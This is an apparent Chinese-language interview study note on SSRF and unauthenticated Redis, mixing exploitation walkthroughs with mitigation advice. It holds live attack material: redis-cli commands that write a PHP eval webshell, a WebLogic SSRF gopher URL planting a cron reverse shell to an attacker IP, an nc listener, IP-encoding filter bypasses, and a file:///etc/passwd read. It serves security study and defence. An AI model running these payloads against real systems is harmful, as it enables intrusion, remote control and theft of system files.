## Redis(SSRF&未授权访问)`<面试>`

### ssrf 怎么用 redis 写 shell ？

**`（1）`SSRF 服务端请求伪造** 

> **一、对内网扫描，获取 banner**  
>
> **二、攻击运行在内网的应用，主要是使用 GET 参数就可以实现的攻击（比如 Struts2，sqli 等）** 
>
> **三、利用协议读取本地文件** 
>
> **四、云计算环境 AWS Google Cloud 环境可以调用内网操作 ECS 的 API** 

`（2）`**如 webligic SSRF 漏洞通过 SSRF 的 gopher 协议操作内网的 redis，利用 redis 将反弹 shell 写入 crontab 定时任务，url 编码，将\r 字符串替换成%0d%0a** 
https://www.jianshu.com/p/42a3bb2b2c2c

------

### redis(6379)未授权访问（redis写webshell）

**`第一步：`通过kail redis-cli连接**

**`第二步：`写入webshell** 

> 1、在攻击机上能用redis-cli连上； 
>
> 2、开了web服务器，并且知道路径（如利用phpinfo，或者错误爆路经）
>
> 3、还需要具有文件读写增删改查权限。

```bash
redis-cli  -h 192.168.56.131 -p 6379
192.168.56.131:6379> config set dir /var/www/html
OK
192.168.56.131:6379> config set dbfilename shell.php
OK
192.168.56.131:6379> set webshell "\n\n\n<?php @eval($_POST['shell']);?>\n\n\n"
OK
192.168.56.131:6379> 
```

![1747580026088](images/1747580026088.png)

![1747580032551](images/1747580032551.png)

`第三步：`**写入webshell时需要使用换行，因为redis写入文件的时候会自带一些版本信息，不换行可能会导致无法执行。**

> 1）同时打开kali  输入：pwd查找当时路径

![1747580092398](images/1747580092398.png)

> 2）输入命令查询：ls

![1747580118354](images/1747580118354.png)

> 3)切换路径：cd /var/www/html 

![1747580159114](images/1747580159114.png)

> 4）查询：ls

![1747580186817](images/1747580186817.png)

> 5）查看命令：cat -n shell.php

![1747580208007](images/1747580208007.png)

> 6）查看开启端口：netstat -ant

![1747580225201](images/1747580225201.png)

> 7）编辑：vim /etc/apache2/apache2.conf 

![1747580260311](images/1747580260311.png)

> 8）切换路径：cd /var/www/html  

![1747580279963](images/1747580279963.png)

> 9）编辑：vim shell.php

![1747580292082](images/1747580292082.png)

> 10）修改权限：chmod 777 shell.php  并ls查询

![1747580304465](images/1747580304465.png)

> 11）查看：cat shell.php

![1747580324623](images/1747580324623.png)

> 12）网站测试：http://192.168.56.131/shell.php

![1747580341471](images/1747580341471.png)

> 13）蚁剑连接木马：http://192.168.56.131/shell.php

![1747580354648](images/1747580354648.png)

![1747580383911](images/1747580383911.png)

------

### WebLogic SSRF漏洞攻击内网Redis反弹shell？

> 1）首先访问WebLogic的漏洞页面

```bash
http://xxx.xxx.xxx.xxx:xxxx[这个是WebLogic服务的IP]/uddiexplorer/SearchPublicRegistries.jsp?operator=http://xxx.xxx.xxx.xxxx[这个是想要探测的内网IP]&rdoSearch=name&txtSearchname=sdf&txtSearchkey=&txtSearchfor=&selfor=Business+location&btnSubmit=Search
```

> 2)内网的端口探测，扫端口得到内网Redis端口为6379

![1747580459665](images/1747580459665.png)

> 3）发送redis命令，将弹shell脚本写入/etc/crontab中，crontab就是linux下的一个定时执行事件的一个程序

```bash
set 1 "\n\n\n\n* * * * root bash -i >& /dev/tcp/xx.xx.xx.xx[这里是你自己的公网IP]/8888[这里是你监听的端口] 0>&1\n\n\n\n" config set dir /etc/config set dbfilename crontab save
```

> 4）通过GET来发送命令的，因此要将上面的命令进行URL编码，同时我们还要制定一个要写入的文件，这里我就叫做test了，最终的URL如下

```bash
?operator=http://192.168.88.160:6379/test%0D%0A%0D%0Aset%201%20%22%5Cn%5Cn%5Cn%5Cn%20%20%20%20*%20root%20bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.168.88.173%2F8888%200%3E%261%5Cn%5Cn%5Cn%5Cn%22%0D%0Aconfig%20set%20dir%20%2Fetc%2F%0D%0Aconfig%20set%20dbfilename%20crontab%0D%0Asave%0D%0A%0D%0Aaaa
```

> 5）在自己的公网IP上监听8888端口

```bash
nc -lvvp 8888
```

> 6）然后发送请求即可反弹shell了

![1747580598987](images/1747580598987.png)

> 7）如果burp的右边出现了你输入的命令的回响，那么证明你发送的命令已经被服务器接受了，反弹shell成功！

![1747580616726](images/1747580616726.png)

------

# SSRF绕过方法

`1、更改IP地址写法`

**一些开发者会通过对传过来的URL参数进行正则匹配的方式来`过滤`掉内网IP，如采用如下正则表达式：**

- #### ^10(\.([2][0-4]\d|[2][5][0-5]|[01]?\d?\d)){3}$

- **^172\.([1][6-9]|[2]\d|3[01])(\.([2][0-4]\d|[2][5][0-5]|[01]?\d?\d)){2}$**

- **^192\.168(\.([2][0-4]\d|[2][5][0-5]|[01]?\d?\d)){2}$**

**对于这种过滤我们可以采用改编IP的写法的方式进行绕过，例如192.168.0.1这个IP地址我们可以改写成：**

- **(1)、8进制格式：0300.0250.0.1**
- **(2)、16进制格式：0x0.0xA8.0.1**
- **(3)、10进制整数格式：3232235521**
- **(4)、16进制整数格式：0xC0A80001**

**还有一种特殊的省略模式，例如10.0.0.1这个IP可以写成10.1**

**`2、利用解析URL所出现的问题`**

**在某些情况下，后端程序可能会对访问的URL进行解析，对解析出来的host地址进行过滤。这时候可能会出现对URL参数解析不当，导致可以绕过过滤。**

`payload`http://www.oldboyedu.com@192.168.0.1/**(域名@ip)**

**当后端程序通过不正确的正则表达式（比如将http之后到com为止的字符内容，也就是www.oldboyedu.com，认为是访问请求的host地址时）对上述URL的内容进行解析的时候，很有可能会认为访问URL的host为www.oldboyedu.com，而实际上这个URL所请求的内容都是192.168.0.1上的内容。**

------

# SSRF防护方法

**`1、防护措施`**

**（黑名单）**

**（1）过滤10.0.0.0/8 、172.16.0.0/12、192.168.0.0/16、localhost私有地址、IPv6地址**

**（2）过滤file:///、dict://、gopher://、ftp:// 危险schema**

**（3）对返回的内容进行识别**

**（4）内网服务开启鉴权（Memcached, Redis, Elasticsearch and MongoDB）**

**`2、最佳防护`**

**（1）使用地址白名单**

**（2）对返回内容进行识别**

**（3）需要使用互联网资源（比如贴吧使用网络图片）而无法使用白名单的情况：首先禁用 CURLOPT_FOLLOWLOCATION；然后通过域名获取目标ip，并过滤内部ip；最后识别返回的内容是否与假定内容一致**

------

# CSRF 和 XSS 和 XXE 有什么区别，以及修复方式？

`XSS` **是跨站脚本攻击，用户提交的数据中可以构造代码来执行，从而实现窃取用户信息等攻击。修复方式：对字符实体进行转义、使用 HTTP Only 来禁止 JavaScript 读取 Cookie 值、输入时校验、输出时采用 html 实体编码。** 

`CSRF` **是跨站请求伪造攻击，XSS 是实现 CSRF 的诸多手段中的一种，是由于没有在关键操作执行时进行是否由用户自愿发起的确认。修复方式：筛选出需要防范 CSRF 的页面然后嵌入 Token、再次输入密码、检验 Referer**  

`XXE` **是 XML 外部实体注入攻击，XML 中可以通过调用实体来请求本地或者远程内容，和远程文件保护类似，会引发相关安全问题，例如敏感文件读取。修复方式：XML 解析库在调用时严格禁止对外部实体的解析。**

![1747580695692](images/1747580695692.png)

------

# XSS与SSRF的区别？

**`SSRF`属于服务端攻击，无需输出就能攻击，利用dnslog来实现攻击的，结果值在dnslog日志体现；**
**`XSS`属于客户端攻击，必须有输入和输出，xss不需要登陆就可以实现脚本攻击**

------

# CSRF、SSRF 和重放攻击有什么区别？

`CSRF` **是跨站请求伪造攻击，由客户端发起；是在建立会话的过程点击；攻击客户端；**
`SSRF` **是服务器端请求伪造，由服务器发起；不需要建立会话过程，是攻击内网** 
`重放攻击`**是将截获的数据包进行重放，达到身份认证等目的**

------

# Gohper协议的应用

**简要介绍：gopher协议是比http协议更早出现的协议，现在已经不常用了，但是在SSRF漏洞利用中gopher可以说是万金油，因为可以使用gopher发送各种格式的请求包，这样变可以解决漏洞点不在GET参数的问题了。(就是把post包修改为get包)** 

`基本协议格式:`**URL:gopher://<host>:<port>/<gopher-path>** 

`payload`

```bash
http://10.0.0.101:99/pikachu-master/vul/ssrf/ssrf_curl.php?url=gopher://10.0.0.101:99/_POST%20/sql/sql.php%20HTTP/1.1%250d%250aHost:%2010.0.0.101:99%250d%250aUser-Agent:%20curl/7.43.0%250d%250aAccept:%20*/*%250d%250aContent-Type:%20application/x-www-form-urlencoded%250d%250a%250d%250aid=1 #注意：请求头和请求体之间有两个回车换行(/r/n --> %250d%250a),中间夹着一个请求空行别忘了
```

![1747656815064](images/1747656815064.png)

> 访问日志，200 OK，说明请求成功

**由于gopher可以构造各种HTTP请求包，所以gopher在SSRF漏洞利用中充当万金油的角色**

**具体的攻击方式可以参考如下链接：** https://blog.chaitin.cn/gopher-attack-surfaces/

------

# **dict协议应用**

 **dict协议是一个字典服务器协议，通常用于让客户端使用过程中能够访问更多的字典源，但是在SSRF中如果可以使用dict协议那么就可以轻易的获取目标服务器端口上运行的服务版本等信息。** 

如请求http://192.168.163.150/test.php?url=dict://192.168.163.1:3306/info 可以获取目标主机的3306端口上运行着mysq-l5.5.55版本的应用。

------

# file协议的运用

**file协议还是和之前文章讲述的一样，此处就使用以下的图片进行展示，不再进行讲述。** 

请求 http://192.168.163.150/test.php?url=file:///etc/passwd便可以获取敏感文件的信息。

------

# 补充

`SSRF中各个编程语言可以使用的协议如下图所示：`

| 协议       | PHP 支持情况             | Java 支持情况    | cURL 支持情况   |    Perl 支持情况    | ASP.NET 支持情况 |
| :--------- | :----------------------- | :--------------- | :-------------- | :-----------------: | :--------------- |
| **http**   | ✔                        | ✔                | ✔               |          ✔          | ✔                |
| **https**  | ✔                        | ✔                | ✔               |          ✔          | ✔                |
| **gopher** | 需 `--with-curlwrappers` | JDK 1.7 之前支持 | 7.49.0 之前支持 |          ✔          | 版本 3 之前支持  |
| **tftp**   | 需 `--with-curlwrappers` | ❌                | 7.49.0 之前支持 |          ❌          | ❌                |
| **dict**   | 需 `--with-curlwrappers` | ❌                | ✔               |          ❌          | ❌                |
| **file**   | ✔                        | ✔                | ✔               |          ✔          | ✔                |
| **ftp**    | ✔                        | ✔                | ✔               |          ✔          | ✔                |
| **imap**   | 需 `--with-curlwrappers` | ❌                | ✔               |          ✔          | ❌                |
| **pop3**   | 需 `--with-curlwrappers` | ❌                | ✔               |          ✔          | ❌                |
| **rtsp**   | 需 `--with-curlwrappers` | ✔                | ✔               |          ✔          | ✔                |
| **smb**    | 需 `--with-curlwrappers` | ✔                | ✔               |          ✔          | ✔                |
| **smtp**   | 需 `--with-curlwrappers` | ❌                | ✔               |          ❌          | ❌                |
| **telnet** | 需 `--with-curlwrappers` | ❌                | ✔               |          ❌          | ❌                |
| **ssh2**   | 受限于 `allow_url_fopen` | ❌                | ❌               | 需 `Net::SSH2` 模块 | ❌                |
| **ogg**    | 受限于 `allow_url_fopen` | ❌                | ❌               |          ❌          | ❌                |
| **expect** | 受限于 `allow_url_fopen` | ❌                | ❌               |          ❌          | ❌                |
| **ldap**   | ❌                        | ❌                | ❌               |          ✔          | ❌                |
| **pip**    | ✔                        | ❌                | ❌               |          ❌          | ❌                |
| **zlib**   | 受限于 `allow_url_fopen` | ❌                | ❌               |          ❌          | ❌                |
| **bzip2**  | 受限于 `allow_url_fopen` | ❌                | ❌               |          ❌          | ❌                |
| **zip**    | 受限于 `allow_url_fopen` | ❌                | ❌               |          ❌          | ❌                |